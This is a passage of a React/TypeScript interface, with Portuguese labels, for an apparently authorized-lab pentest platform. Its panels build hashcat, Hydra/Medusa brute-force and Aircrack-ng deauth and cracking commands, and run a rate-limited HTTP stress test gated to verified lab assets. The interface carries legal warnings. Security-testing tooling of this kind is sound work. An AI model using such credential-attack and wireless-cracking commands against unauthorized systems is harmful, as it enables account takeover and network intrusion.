              onClick={() =>
                run(async () => {
                  if (!token) return;
                  setHashResult(await identifyHashTool(token, hashValue.trim()));
                })
              }
            >
              {loading ? <Loader2 className="h-4 w-4 mr-2 animate-spin" /> : null}
              Identificar formato
            </Button>
            {hashResult && (
              <div className="space-y-2 text-xs">
                {hashResult.candidates.length === 0 && (
                  <p className="text-slate-500">Nenhum formato reconhecido.</p>
                )}
                {hashResult.candidates.map((candidate, index) => (
                  <div
                    key={`${candidate.hash_type}-${index}`}
                    className="rounded-md border border-slate-200 dark:border-slate-800 p-2 space-y-1"
                  >
                    <div className="flex flex-wrap items-center gap-1.5">
                      <Badge variant="outline">{candidate.hash_type}</Badge>
                      <Badge variant="secondary">Confiança {candidate.confidence}</Badge>
                      {candidate.hashcat_mode !== null && (
                        <Badge variant="outline">hashcat -m {candidate.hashcat_mode}</Badge>
                      )}
                    </div>
                    <p className="text-slate-500">{candidate.notes}</p>
                  </div>
                ))}
                {hashResult.commands.length > 0 && (
                  <div className="space-y-1">
                    <p className="font-semibold">Comandos sugeridos</p>
                    {hashResult.commands.map((command) => (
                      <div key={command} className="flex items-start gap-2">
                        <pre className="flex-1 overflow-x-auto rounded bg-slate-950 p-2 text-[11px] text-slate-200">
                          {command}
                        </pre>
                        <CopyTextButton value={command} />
                      </div>
                    ))}
                  </div>
                )}
                <ul className="list-disc pl-5 text-amber-300 space-y-1">
                  {hashResult.notes.map((note) => <li key={note}>{note}</li>)}
                </ul>
              </div>
            )}
          </div>
        )}

        {mode === "wordlist" && (
          <div className="space-y-3">
            <label className="grid gap-1 text-xs font-medium">
              Palavras-base (separadas por vírgula)
              <input
                className={toolFieldClass}
                value={baseWords}
                onChange={(event) => setBaseWords(event.target.value)}
              />
            </label>
            <div className="flex flex-wrap gap-4 text-xs">
              <label className="flex items-center gap-2">
                <input
                  type="checkbox"
                  checked={includeYears}
                  onChange={(event) => setIncludeYears(event.target.checked)}
                />
                Incluir anos
              </label>
              <label className="flex items-center gap-2">
                <input
                  type="checkbox"
                  checked={includeSuffixes}
                  onChange={(event) => setIncludeSuffixes(event.target.checked)}
                />
                Incluir sufixos
              </label>
              <label className="flex items-center gap-2">
                <input
                  type="checkbox"
                  checked={leetspeak}
                  onChange={(event) => setLeetspeak(event.target.checked)}
                />
                Leetspeak
              </label>
              <label className="flex items-center gap-2">
                Máximo
                <input
                  type="number"
                  min={1}
                  max={500}
                  value={maxResults}
                  onChange={(event) => setMaxResults(Number(event.target.value))}
                  className="h-8 w-20 rounded border border-slate-300 dark:border-slate-700 bg-white dark:bg-slate-900 px-2"
                />
              </label>
            </div>
            <Button
              type="button"
              disabled={!token || !baseWords.trim() || loading}
              onClick={() =>
                run(async () => {
                  if (!token) return;
                  setWordlistResult(
                    await generateWordlistTool(token, {
                      base_words: baseWords
                        .split(",")
                        .map((word) => word.trim())
                        .filter(Boolean),
                      include_years: includeYears,
                      include_suffixes: includeSuffixes,
                      leetspeak,
                      max_results: maxResults,
                    })
                  );
                })
              }
            >
              {loading ? <Loader2 className="h-4 w-4 mr-2 animate-spin" /> : null}
              Gerar wordlist
            </Button>
            {wordlistResult && (
              <div className="space-y-2">
                <div className="flex items-center justify-between text-xs">
                  <span>{wordlistResult.count} candidatos</span>
                  <CopyTextButton value={wordlistResult.words.join("\n")} label="Copiar lista" />
                </div>
                <div className="flex flex-wrap gap-1 max-h-40 overflow-y-auto">
                  {wordlistResult.words.map((word) => (
                    <Badge key={word} variant="outline">{word}</Badge>
                  ))}
                </div>
                <ul className="list-disc pl-5 text-xs text-amber-300 space-y-1">
                  {wordlistResult.notes.map((note) => <li key={note}>{note}</li>)}
                </ul>
              </div>
            )}
          </div>
        )}

        {mode === "command" && (
          <div className="space-y-3">
            <div className="grid grid-cols-1 md:grid-cols-3 gap-2">
              <label className="grid gap-1 text-xs font-medium">
                Host alvo
                <input
                  className={toolFieldClass}
                  value={targetHost}
                  onChange={(event) => setTargetHost(event.target.value)}
                />
              </label>
              <label className="grid gap-1 text-xs font-medium">
                Serviço
                <select
                  className={toolFieldClass}
                  value={service}
                  onChange={(event) => setService(event.target.value)}
                >
                  <option value="ssh">SSH</option>
                  <option value="ftp">FTP</option>
                  <option value="rdp">RDP</option>
                  <option value="smb">SMB</option>
                  <option value="telnet">Telnet</option>
                  <option value="mysql">MySQL</option>
                  <option value="postgres">PostgreSQL</option>
                  <option value="http-get">HTTP GET</option>
                  <option value="http-post-form">HTTP POST Form</option>
                </select>
              </label>
              <label className="grid gap-1 text-xs font-medium">
                Usuário
                <input
                  className={toolFieldClass}
                  value={username}
                  onChange={(event) => setUsername(event.target.value)}
                />
              </label>
            </div>
            <label className="grid gap-1 text-xs font-medium">
              Caminho da wordlist
              <input
                className={toolFieldClass}
                value={wordlistPath}
                onChange={(event) => setWordlistPath(event.target.value)}
              />
            </label>
            <label className="grid gap-1 text-xs font-medium">
              Threads (máximo 4)
              <input
                type="number"
                min={1}
                max={4}
                value={threads}
                onChange={(event) => setThreads(Number(event.target.value))}
                className={toolFieldClass}
              />
            </label>
            <Button
              type="button"
              disabled={!token || !targetHost.trim() || loading}
              onClick={() =>
                run(async () => {
                  if (!token) return;
                  setCommandResult(
                    await buildCredentialCommands(token, {
                      target_host: targetHost.trim(),
                      service,
                      username: username.trim() || undefined,
                      wordlist_path: wordlistPath.trim(),
                      threads,
                    })
                  );
                })
              }
            >
              {loading ? <Loader2 className="h-4 w-4 mr-2 animate-spin" /> : null}
              Montar comandos
            </Button>
            {commandResult && (
              <div className="space-y-2 text-xs">
                {[["Hydra", commandResult.hydra], ["Medusa", commandResult.medusa]].map(
                  ([label, command]) => (
                    <div key={label} className="space-y-1">
                      <div className="flex items-center justify-between">
                        <span className="font-semibold">{label}</span>
                        <CopyTextButton value={command} />
                      </div>
                      <pre className="overflow-x-auto rounded bg-slate-950 p-2 text-[11px] text-slate-200">
                        {command}
                      </pre>
                    </div>
                  )
                )}
                <ul className="list-disc pl-5 text-amber-300 space-y-1">
                  {commandResult.notes.map((note) => <li key={note}>{note}</li>)}
                </ul>
              </div>
            )}
          </div>
        )}
      </CardContent>
    </Card>
  );
}

// ---------------------------------------------------------------------------
// 1. Wireless Lab
// ---------------------------------------------------------------------------

function WirelessLabWorkspace({ token }: { token: string | null }) {
  const [action, setAction] = useState("CAPTURE");
  const [interfaceName, setInterfaceName] = useState("wlan0mon");
  const [bssid, setBssid] = useState("AA:BB:CC:DD:EE:FF");
  const [channel, setChannel] = useState(6);
  const [captureFile, setCaptureFile] = useState("lab-capture");
  const [wordlistPath, setWordlistPath] = useState("/usr/share/wordlists/rockyou.txt");
  const [result, setResult] = useState<WirelessPlanResponse | null>(null);
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState<string | null>(null);

  async function handleRun(event: React.FormEvent) {
    event.preventDefault();
    if (!token) return;
    setLoading(true);
    setError(null);
    try {
      setResult(
        await buildWirelessPlan(token, {
          action,
          interface: interfaceName,
          bssid: bssid.trim() || undefined,
          channel,
          capture_file: captureFile,
          wordlist_path: wordlistPath,
        })
      );
    } catch (err) {
      setError(err instanceof Error ? err.message : "Falha no plano wireless.");
    } finally {
      setLoading(false);
    }
  }

  return (
    <Card>
      <CardHeader>
        <CardTitle className="flex items-center gap-2 text-base">
          <RadioTower className="h-5 w-5 text-indigo-400" />
          Wireless Lab · Monitor, Captura, Deauth e Handshake
        </CardTitle>
        <p className="text-xs text-slate-500 dark:text-slate-400">
          Gera passos e comandos Aircrack-ng para laboratório autorizado. Nada é
          executado pelo backend.
        </p>
      </CardHeader>
      <CardContent className="space-y-4">
        <form className="grid gap-3" onSubmit={handleRun}>
          <div className="grid grid-cols-1 md:grid-cols-3 gap-2">
            <label className="grid gap-1 text-xs font-medium">
              Ação
              <select
                className={toolFieldClass}
                value={action}
                onChange={(event) => setAction(event.target.value)}
              >
                <option value="MONITOR">Ativar monitor mode</option>
                <option value="CAPTURE">Capturar handshake</option>
                <option value="DEAUTH">Deauth controlado</option>
                <option value="HANDSHAKE">Validar handshake</option>
                <option value="CRACK">Testar wordlist offline</option>
              </select>
            </label>
            <label className="grid gap-1 text-xs font-medium">
              Interface
              <input
                className={toolFieldClass}
                value={interfaceName}
                onChange={(event) => setInterfaceName(event.target.value)}
              />
            </label>
            <label className="grid gap-1 text-xs font-medium">
              BSSID
              <input
                className={toolFieldClass}
                value={bssid}
                onChange={(event) => setBssid(event.target.value)}
              />
            </label>
          </div>
          <div className="grid grid-cols-1 md:grid-cols-3 gap-2">
            <label className="grid gap-1 text-xs font-medium">
              Canal
              <input
                type="number"
                min={1}
                max={200}
                className={toolFieldClass}
                value={channel}
                onChange={(event) => setChannel(Number(event.target.value))}
              />
            </label>
            <label className="grid gap-1 text-xs font-medium">
              Arquivo de captura
              <input
                className={toolFieldClass}
                value={captureFile}
                onChange={(event) => setCaptureFile(event.target.value)}
              />
            </label>
            <label className="grid gap-1 text-xs font-medium">
              Wordlist
              <input
                className={toolFieldClass}
                value={wordlistPath}
                onChange={(event) => setWordlistPath(event.target.value)}
              />
            </label>
          </div>
          <Button type="submit" disabled={!token || loading}>
            {loading ? <Loader2 className="h-4 w-4 mr-2 animate-spin" /> : null}
            Gerar plano wireless
          </Button>
        </form>

        {error && <p role="alert" className="text-xs text-red-400">{error}</p>}

        {result && (
          <div className="space-y-3 border-t border-slate-200 dark:border-slate-800 pt-4 text-xs">
            <div className="rounded-md border border-amber-500/40 bg-amber-500/10 p-3 text-amber-200">
              <strong>Aviso legal:</strong> {result.legal_warning}
            </div>
            <div>
              <p className="font-semibold mb-1">Passos</p>
              <ol className="list-decimal pl-5 space-y-1">
                {result.steps.map((step) => <li key={step}>{step}</li>)}
              </ol>
            </div>
            <div className="space-y-2">
              <p className="font-semibold">Comandos</p>
              {result.commands.map((command) => (
                <div key={command} className="flex items-start gap-2">
                  <pre className="flex-1 overflow-x-auto rounded bg-slate-950 p-2 text-[11px] text-slate-200">
                    {command}
                  </pre>
                  <CopyTextButton value={command} />
                </div>
              ))}
            </div>
            <ul className="list-disc pl-5 text-amber-300 space-y-1">
              {result.notes.map((note) => <li key={note}>{note}</li>)}
            </ul>
          </div>
        )}
      </CardContent>
    </Card>
  );
}

// ---------------------------------------------------------------------------
// 1. DoS Resilience Lab
// ---------------------------------------------------------------------------

function DosLabWorkspace({
  token,
  assets,
}: {
  token: string | null;
  assets: AssetResponse[];
}) {
  const labAssets = assets.filter(
    (asset) => asset.environment === "LAB" && asset.authorization_status === "VERIFIED"
  );
  const [assetId, setAssetId] = useState("");
  const [duration, setDuration] = useState(5);
  const [concurrency, setConcurrency] = useState(3);
  const [rps, setRps] = useState(10);
  const [path, setPath] = useState("/");
  const [method, setMethod] = useState<"GET" | "HEAD">("GET");
  const [result, setResult] = useState<DosLabResponse | null>(null);
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState<string | null>(null);
  const [limits, setLimits] = useState<DosLabLimitsResponse>({
    max_duration_seconds: 10,
    max_concurrency: 5,
    max_requests_per_second: 20,
    absolute_max_duration_seconds: 60,
    absolute_max_concurrency: 20,
    absolute_max_requests_per_second: 100,
  });

  useEffect(() => {
    if (!token) return;
    let active = true;
    fetchDosLabLimits(token)
      .then((loaded) => {
        if (!active) return;
        setLimits(loaded);
        setDuration((value) => Math.min(value, loaded.max_duration_seconds));
        setConcurrency((value) => Math.min(value, loaded.max_concurrency));
        setRps((value) => Math.min(value, loaded.max_requests_per_second));
      })
      .catch(() => {
        // Mantém os limites padrão se a consulta falhar.
      });
    return () => {
      active = false;
    };
  }, [token]);

  async function handleRun(event: React.FormEvent) {
    event.preventDefault();
    if (!token || !assetId) return;
    setLoading(true);
    setError(null);
    try {
      setResult(
        await runDosLab(token, {
          asset_id: assetId,
          duration_seconds: duration,
          concurrency,
          requests_per_second: rps,
          path,
          method,
        })
      );
    } catch (err) {
      setError(err instanceof Error ? err.message : "Falha no stress test.");
    } finally {
      setLoading(false);
    }
  }

  return (
    <Card>
      <CardHeader>
        <CardTitle className="flex items-center gap-2 text-base">
          <Flame className="h-5 w-5 text-red-400" />
          DoS Resilience Lab · Stress Test HTTP Controlado
        </CardTitle>
        <p className="text-xs text-slate-500 dark:text-slate-400">
          Mede latência e taxa de erro com limites rígidos. Não implementa SYN flood,
          UDP flood, spoofing ou amplificação.
        </p>
      </CardHeader>
      <CardContent className="space-y-4">
        <div className="rounded-md border border-red-500/40 bg-red-500/10 p-3 text-xs text-red-200">
          <strong>Limites máximos por execução:</strong> somente ativo LAB, HTTP GET/HEAD,
          até {limits.max_duration_seconds}s, {limits.max_concurrency} conexões e{" "}
          {limits.max_requests_per_second} req/s. Ajuste os parâmetros abaixo até esses
          tetos. O teste para automaticamente se a taxa de erro passar de 50% após 20
          amostras.
        </div>

        {labAssets.length === 0 && (
          <p className="text-sm text-slate-500 dark:text-slate-400">
            Cadastre e verifique um ativo LAB para habilitar o stress test.
          </p>
        )}

        <form className="grid gap-3" onSubmit={handleRun}>
          <label className="grid gap-1 text-xs font-medium">
            Ativo LAB
            <select
              className={toolFieldClass}
              value={assetId}
              onChange={(event) => setAssetId(event.target.value)}
              disabled={labAssets.length === 0}
              required
            >
              {labAssets.length === 0 ? (
                <option value="">Nenhum ativo LAB verificado</option>
              ) : (
                <>
                  <option value="">Selecione um ativo LAB verificado</option>
                  {labAssets.map((asset) => (
                    <option key={asset.id} value={asset.id}>
                      {asset.name} ({asset.hostname})
                    </option>
                  ))}
                </>
              )}
            </select>
          </label>

          <div className="flex flex-wrap items-center gap-2">
            <span className="text-xs font-semibold text-slate-500">
              Presets:
            </span>
            <Button
              type="button"
              size="sm"
              variant="outline"
              onClick={() => {
                setDuration(5);
                setConcurrency(2);
                setRps(5);
              }}
            >
              Leve · 5s · 2 · 5/s
            </Button>
            <Button
              type="button"
              size="sm"
              variant="outline"
              onClick={() => {
                setDuration(5);
                setConcurrency(3);
                setRps(10);
              }}
            >
              Padrão · 5s · 3 · 10/s
            </Button>
            <Button
              type="button"
              size="sm"
              variant="outline"
              onClick={() => {
                setDuration(limits.max_duration_seconds);
                setConcurrency(limits.max_concurrency);
                setRps(limits.max_requests_per_second);
              }}
            >
              Máximo · {limits.max_duration_seconds}s · {limits.max_concurrency} ·{" "}
              {limits.max_requests_per_second}/s
            </Button>
          </div>

          <p className="text-xs text-slate-500 dark:text-slate-400">
            Configuração atual: <strong>{duration}s</strong> ·{" "}
            <strong>{concurrency} conexões</strong> · <strong>{rps} req/s</strong>
          </p>

          <div className="grid grid-cols-1 md:grid-cols-3 gap-2">
            <label className="grid gap-1 text-xs font-medium">
              Duração (s) — máx. {limits.max_duration_seconds}
              <input
                type="number"
                min={1}
                max={limits.max_duration_seconds}
                className={toolFieldClass}
                value={duration}
                onChange={(event) => setDuration(Number(event.target.value))}
              />
            </label>
            <label className="grid gap-1 text-xs font-medium">
              Concorrência — máx. {limits.max_concurrency}
              <input
                type="number"
                min={1}
                max={limits.max_concurrency}
                className={toolFieldClass}
                value={concurrency}
                onChange={(event) => setConcurrency(Number(event.target.value))}
              />
            </label>
            <label className="grid gap-1 text-xs font-medium">
              Requisições/s — máx. {limits.max_requests_per_second}
              <input
                type="number"
                min={1}
                max={limits.max_requests_per_second}
                className={toolFieldClass}
                value={rps}
                onChange={(event) => setRps(Number(event.target.value))}
              />
            </label>
          </div>
          <div className="grid grid-cols-1 md:grid-cols-2 gap-2">
            <label className="grid gap-1 text-xs font-medium">
              Caminho
              <input
                className={toolFieldClass}
                value={path}
                onChange={(event) => setPath(event.target.value)}
              />
            </label>
            <label className="grid gap-1 text-xs font-medium">
              Método
              <select
                className={toolFieldClass}
                value={method}
                onChange={(event) => setMethod(event.target.value as "GET" | "HEAD")}
              >
                <option value="GET">GET</option>
                <option value="HEAD">HEAD</option>
              </select>
            </label>
          </div>
          <Button type="submit" disabled={!token || !assetId || loading}>
            {loading ? <Loader2 className="h-4 w-4 mr-2 animate-spin" /> : null}
            Executar stress test controlado
          </Button>
        </form>

        {error && <p role="alert" className="text-xs text-red-400">{error}</p>}

        {result && (
          <div className="space-y-3 border-t border-slate-200 dark:border-slate-800 pt-4 text-xs">
            <div className="rounded-md border border-amber-500/40 bg-amber-500/10 p-3 text-amber-200">
              {result.legal_warning}
            </div>
            <div className="grid grid-cols-2 md:grid-cols-4 gap-2">
              <div className="rounded border border-slate-200 dark:border-slate-800 p-2">
                <p className="text-slate-500">Requisições</p>
                <p className="text-lg font-semibold">{result.total_requests}</p>
              </div>
              <div className="rounded border border-slate-200 dark:border-slate-800 p-2">
                <p className="text-slate-500">Sucesso</p>
                <p className="text-lg font-semibold text-emerald-400">{result.successful_requests}</p>
              </div>
              <div className="rounded border border-slate-200 dark:border-slate-800 p-2">
                <p className="text-slate-500">Falhas</p>
                <p className="text-lg font-semibold text-red-400">{result.failed_requests}</p>
              </div>
              <div className="rounded border border-slate-200 dark:border-slate-800 p-2">
                <p className="text-slate-500">Erro</p>
                <p className="text-lg font-semibold">{result.error_rate_percent}%</p>
              </div>
            </div>
            <div className="grid grid-cols-2 md:grid-cols-4 gap-2">
              <div className="rounded border border-slate-200 dark:border-slate-800 p-2">
                <p className="text-slate-500">Latência média</p>
                <p className="font-semibold">{result.average_latency_ms} ms</p>
              </div>
              <div className="rounded border border-slate-200 dark:border-slate-800 p-2">
                <p className="text-slate-500">P95</p>
                <p className="font-semibold">{result.p95_latency_ms} ms</p>
              </div>
              <div className="rounded border border-slate-200 dark:border-slate-800 p-2">
                <p className="text-slate-500">RPS real</p>
                <p className="font-semibold">{result.requests_per_second}</p>
              </div>
              <div className="rounded border border-slate-200 dark:border-slate-800 p-2">
                <p className="text-slate-500">Duração</p>
                <p className="font-semibold">{result.duration_seconds}s</p>
              </div>
            </div>
            <div>
              <p className="font-semibold mb-1">Códigos de resposta</p>
              <div className="flex flex-wrap gap-1">
                {Object.entries(result.status_codes).map(([code, count]) => (
                  <Badge key={code} variant="outline">{code}: {count}</Badge>
                ))}
              </div>
            </div>
            <ul className="list-disc pl-5 text-amber-300 space-y-1">
              {result.notes.map((note) => <li key={note}>{note}</li>)}
            </ul>
          </div>
        )}
      </CardContent>
    </Card>
  );
}

// ---------------------------------------------------------------------------
// 1. Pentest Assistant
// ---------------------------------------------------------------------------

function PentestAssistantWorkspace({
  token,
  assets,
  onNavigateToScans,
}: {
  token: string | null;
  assets: AssetResponse[];
  onNavigateToScans?: () => void;
}) {
  const [selectedAssetId, setSelectedAssetId] = useState<string>("");
  const [assetType, setAssetType] = useState<
    "WEB_APP" | "REST_API" | "GRAPHQL_API" | "DOMAIN"
  >("WEB_APP");
  const [environment, setEnvironment] = useState<
    "PRODUCTION" | "STAGING" | "DEVELOPMENT" | "LAB"
  >("LAB");
  const [targetLabel, setTargetLabel] = useState<string>(
    "Aplicação de Laboratório Local"
  );
  const [plan, setPlan] = useState<PentestPlanResponse | null>(null);
  const [completedSteps, setCompletedSteps] = useState<Record<string, boolean>>(
    {}
  );
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState<string | null>(null);

  async function handleGeneratePlan() {
    setLoading(true);
    setError(null);
    try {
      const result = await fetchPentestPlan(
        selectedAssetId
          ? { asset_id: selectedAssetId }
          : {
              asset_type: assetType,
              environment,
              target_label: targetLabel,
            },
        token
      );
      setPlan(result);
    } catch (err) {
      setError(
        err instanceof Error ? err.message : "Erro ao gerar roteiro WSTG."
      );
    } finally {
      setLoading(false);
    }
  }

  const checkedCount = plan
    ? plan.phases
        .flatMap((p) => p.steps)
        .filter((s) => completedSteps[s.step_id]).length
    : 0;

  return (
    <Card>
      <CardHeader>
        <div className="flex flex-wrap items-center justify-between gap-2">
          <div>
            <CardTitle className="flex items-center gap-2 text-base">
              <Shield className="h-5 w-5 text-red-400" />
              Pentest Assistant · Roteiro Guiado OWASP WSTG
            </CardTitle>
            <p className="text-xs text-slate-500 dark:text-slate-400 mt-1">
              Orquestra etapas técnicas não destrutivas correlacionadas aos 53
              checks (`CHK-*`) e guardrails de produção.
            </p>
          </div>
          {onNavigateToScans && (
            <Button
              type="button"
              size="sm"
              variant="outline"
              onClick={onNavigateToScans}
            >
              Abrir Auditorias &amp; Scans
            </Button>
          )}
        </div>
      </CardHeader>
      <CardContent className="space-y-4">
        <div className="grid grid-cols-1 md:grid-cols-4 gap-3">
          {token && assets.length > 0 && (
            <div>
              <label
                htmlFor="pt-asset-select"
                className="block text-xs font-medium mb-1"
              >
                Ativo Autorizado (opcional)
              </label>
              <select
                id="pt-asset-select"
                value={selectedAssetId}
                onChange={(e) => setSelectedAssetId(e.target.value)}
                className="w-full h-9 rounded-md border border-slate-300 dark:border-slate-700 bg-white dark:bg-slate-900 px-2.5 text-xs"
              >
                <option value="">Planejamento manual (sem ativo)</option>
                {assets.map((a) => (
                  <option key={a.id} value={a.id}>
                    {a.name} ({a.environment} · {a.authorization_status})
                  </option>
                ))}
              </select>
            </div>
          )}

          <div>
            <label
              htmlFor="pt-asset-type"
              className="block text-xs font-medium mb-1"
            >
              Tipo de Alvo
            </label>
            <select
              id="pt-asset-type"
              disabled={Boolean(selectedAssetId)}
              value={assetType}
              onChange={(e) =>
                setAssetType(
                  e.target.value as
                    | "WEB_APP"
                    | "REST_API"
                    | "GRAPHQL_API"
                    | "DOMAIN"
                )
              }
              className="w-full h-9 rounded-md border border-slate-300 dark:border-slate-700 bg-white dark:bg-slate-900 px-2.5 text-xs disabled:opacity-50"
            >
              <option value="WEB_APP">WEB_APP</option>
              <option value="REST_API">REST_API</option>
              <option value="GRAPHQL_API">GRAPHQL_API</option>
              <option value="DOMAIN">DOMAIN</option>
            </select>
          </div>

          <div>
            <label htmlFor="pt-env" className="block text-xs font-medium mb-1">
              Ambiente
            </label>
            <select
              id="pt-env"
              disabled={Boolean(selectedAssetId)}
              value={environment}
              onChange={(e) =>
                setEnvironment(
                  e.target.value as
                    | "PRODUCTION"
                    | "STAGING"
                    | "DEVELOPMENT"
                    | "LAB"
                )
              }
              className="w-full h-9 rounded-md border border-slate-300 dark:border-slate-700 bg-white dark:bg-slate-900 px-2.5 text-xs disabled:opacity-50"
            >
              <option value="LAB">LAB</option>
              <option value="DEVELOPMENT">DEVELOPMENT</option>
              <option value="STAGING">STAGING</option>
              <option value="PRODUCTION">PRODUCTION</option>
            </select>
          </div>

          <div>
            <label
              htmlFor="pt-label"
              className="block text-xs font-medium mb-1"
            >
              Identificação do Escopo
            </label>
            <input
              id="pt-label"
              type="text"
              disabled={Boolean(selectedAssetId)}
              value={targetLabel}
              onChange={(e) => setTargetLabel(e.target.value)}
              className="w-full h-9 rounded-md border border-slate-300 dark:border-slate-700 bg-white dark:bg-slate-900 px-2.5 text-xs disabled:opacity-50"
            />
          </div>
        </div>

        <Button
          type="button"
          onClick={handleGeneratePlan}
          disabled={loading}
        >
          {loading ? (
            <Loader2 className="h-4 w-4 mr-2 animate-spin" />
          ) : (
            <Play className="h-4 w-4 mr-2" />
          )}
          Gerar Roteiro Guiado OWASP WSTG
        </Button>

        {error && (
          <div
            role="alert"
            className="p-3 rounded-md border border-red-500/40 bg-red-500/10 text-xs text-red-400"
          >
            {error}
          </div>
        )}

        {plan && (
          <div className="space-y-4 pt-2 border-t border-slate-200 dark:border-slate-800">
            <div className="flex flex-wrap items-center justify-between gap-2">
              <div className="flex flex-wrap items-center gap-2 text-xs">
                <Badge variant="default">{plan.target_name}</Badge>
                <Badge variant="outline">{plan.asset_type}</Badge>
                <Badge variant="outline">{plan.environment}</Badge>
                <Badge
                  variant={
                    plan.authorization_status === "VERIFIED"
                      ? "success"
                      : "warning"
                  }
                >
                  Autorização: {plan.authorization_status}
                </Badge>
              </div>
              <div className="text-xs text-slate-400">
                Checklist manual: <strong>{checkedCount}</strong>/
                {plan.total_steps} · Cobertos no motor:{" "}
                <strong>{plan.automated_covered_steps}</strong> · Achados abertos:{" "}
                <strong>{plan.open_findings_count}</strong>
              </div>
            </div>

            {plan.authorization_warning && (
              <div className="p-3 rounded-md border border-amber-500/40 bg-amber-500/10 text-xs text-amber-300 flex items-start gap-2">
                <AlertTriangle className="h-4 w-4 shrink-0 mt-0.5" />
                <span>{plan.authorization_warning}</span>
              </div>
            )}

            <div className="space-y-3">
              {plan.phases.map((phase) => (
                <div
                  key={phase.phase_number}
                  className="rounded-lg border border-slate-200 dark:border-slate-800 p-4 space-y-2.5"
                >
                  <div>
                    <h4 className="font-semibold text-sm">{phase.name}</h4>
                    <p className="text-xs text-slate-500 dark:text-slate-400">
                      {phase.description}
                    </p>
                  </div>
                  <div className="space-y-2">
                    {phase.steps.map((step) => (
                      <div
                        key={step.step_id}
                        className="p-3 rounded-md bg-slate-50 dark:bg-slate-900/60 border border-slate-200/80 dark:border-slate-800/80 flex flex-col gap-1.5"
                      >
                        <div className="flex flex-wrap items-center justify-between gap-2">
                          <label className="flex items-center gap-2 text-xs font-semibold cursor-pointer">
                            <input
                              type="checkbox"
                              checked={Boolean(completedSteps[step.step_id])}
                              onChange={(e) =>
                                setCompletedSteps((prev) => ({
                                  ...prev,
                                  [step.step_id]: e.target.checked,
                                }))
                              }
                            />
                            <span>
                              [{step.step_id}] {step.title}
                            </span>
                          </label>
                          <div className="flex items-center gap-1.5">
                            <Badge variant="outline">{step.wstg_ref}</Badge>
                            {step.automated_status === "COVERED_PASSED" && (
                              <Badge variant="success">Motor: Aprovado</Badge>
                            )}
                            {step.automated_status ===
                              "COVERED_WITH_FINDINGS" && (
                              <Badge variant="critical">
                                Motor: {step.related_findings_count} achado(s)
                              </Badge>
                            )}
                            {step.automated_status ===
                              "BLOCKED_IN_PRODUCTION" && (
                              <Badge variant="warning">
                                Bloqueado em Produção
                              </Badge>
                            )}
                            {step.automated_status === "NOT_YET_RUN" && (
                              <Badge variant="secondary">Pendente de Scan</Badge>
                            )}
                          </div>
                        </div>
                        <p className="text-xs text-slate-600 dark:text-slate-300">
                          <strong>Objetivo:</strong> {step.objective}
                        </p>
                        <p className="text-xs text-slate-500 dark:text-slate-400">
                          <strong>Técnica segura:</strong> {step.safe_technique}
                        </p>
                        <div className="flex flex-wrap gap-1 pt-0.5">
                          {step.mapped_checks.map((chk) => (
                            <span
                              key={chk}
                              className="text-[10px] font-mono px-1.5 py-0.5 rounded bg-slate-200 dark:bg-slate-800 text-slate-700 dark:text-slate-300"
                            >
                              {chk}
                            </span>
                          ))}
                        </div>
                      </div>
                    ))}
                  </div>
                </div>
              ))}
            </div>
          </div>
        )}
      </CardContent>
    </Card>
  );
}

// ---------------------------------------------------------------------------
// 2. Password Tools
// ---------------------------------------------------------------------------

function PasswordToolsWorkspace({ token }: { token: string | null }) {
  const [mode, setMode] = useState<"RANDOM" | "PASSPHRASE">("RANDOM");
  const [length, setLength] = useState<number>(20);
  const [wordCount, setWordCount] = useState<number>(5);
  const [includeUpper, setIncludeUpper] = useState(true);
  const [includeLower, setIncludeLower] = useState(true);
  const [includeDigits, setIncludeDigits] = useState(true);
  const [includeSymbols, setIncludeSymbols] = useState(true);
  const [excludeAmbiguous, setExcludeAmbiguous] = useState(false);

  const [generatedResult, setGeneratedResult] =
    useState<PasswordGenerateResponse | null>(null);
  const [passwordToAnalyze, setPasswordToAnalyze] = useState("");
  const [analysisResult, setAnalysisResult] =
    useState<PasswordAnalyzeResponse | null>(null);
  const [loadingGen, setLoadingGen] = useState(false);
  const [loadingAna, setLoadingAna] = useState(false);
  const [error, setError] = useState<string | null>(null);

  async function handleGenerate() {
    setLoadingGen(true);
    setError(null);
    try {
      const res = await generatePasswordTool(
        mode === "RANDOM"
          ? {
              mode,
              length,
              include_uppercase: includeUpper,
              include_lowercase: includeLower,
              include_digits: includeDigits,
              include_symbols: includeSymbols,
              exclude_ambiguous: excludeAmbiguous,
            }
          : {
              mode,
              word_count: wordCount,
              separator: "-",
              include_number: true,
            },
        token
      );
      setGeneratedResult(res);
    } catch (err) {
      setError(err instanceof Error ? err.message : "Erro ao gerar senha.");
    } finally {
      setLoadingGen(false);
    }
  }

  async function handleAnalyze(targetPwd?: string) {
    const pwd = targetPwd ?? passwordToAnalyze;
    if (!pwd) return;
    setLoadingAna(true);
    setError(null);
    try {
      const res = await analyzePasswordTool(pwd, token);
      setAnalysisResult(res);
    } catch (err) {
      setError(err instanceof Error ? err.message : "Erro ao analisar senha.");
    } finally {
      setLoadingAna(false);
    }
  }

  return (
    <Card>
      <CardHeader>
        <CardTitle className="flex items-center gap-2 text-base">
          <KeyRound className="h-5 w-5 text-amber-400" />
          Password Tools · Geração CSPRNG e Auditoria de Força
        </CardTitle>
        <p className="text-xs text-slate-500 dark:text-slate-400">
          Nenhuma senha gerada ou analisada é armazenada no banco de dados ou
          registrada na trilha de auditoria.
        </p>
      </CardHeader>
      <CardContent className="space-y-4">
        {error && (
          <div
            role="alert"
            className="p-3 rounded-md border border-red-500/40 bg-red-500/10 text-xs text-red-400"
          >
            {error}
          </div>
        )}

        <div className="grid grid-cols-1 lg:grid-cols-2 gap-6">
          {/* Gerador */}
          <div className="space-y-3 p-4 rounded-lg border border-slate-200 dark:border-slate-800">
            <h4 className="font-semibold text-sm">Gerador Criptográfico</h4>
            <div className="flex gap-2">
              <Button
                type="button"
                size="sm"
                variant={mode === "RANDOM" ? "default" : "outline"}
                onClick={() => setMode("RANDOM")}
              >
                Aleatória (Alta Entropia)
              </Button>
              <Button
                type="button"
                size="sm"
                variant={mode === "PASSPHRASE" ? "default" : "outline"}
                onClick={() => setMode("PASSPHRASE")}
              >
                Passphrase (Diceware)
              </Button>
            </div>

            {mode === "RANDOM" ? (
              <div className="space-y-2 text-xs">
                <label className="block">
                  Comprimento: <strong>{length}</strong> caracteres
                  <input
                    type="range"
                    min={8}
                    max={64}
                    value={length}
                    onChange={(e) => setLength(Number(e.target.value))}
                    className="w-full mt-1"
                  />
